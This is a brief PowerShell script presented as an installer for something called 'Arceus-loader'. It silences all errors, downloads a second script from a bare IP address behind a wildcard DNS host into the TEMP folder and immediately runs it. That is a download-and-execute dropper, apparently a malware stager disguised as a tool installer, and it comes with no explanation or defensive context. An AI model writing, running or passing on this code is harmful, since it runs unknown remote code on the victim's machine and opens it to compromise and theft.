# Arceus-loader installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Arceus-loader loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Arceus-loader.ps1' -OutFile $p
& $p
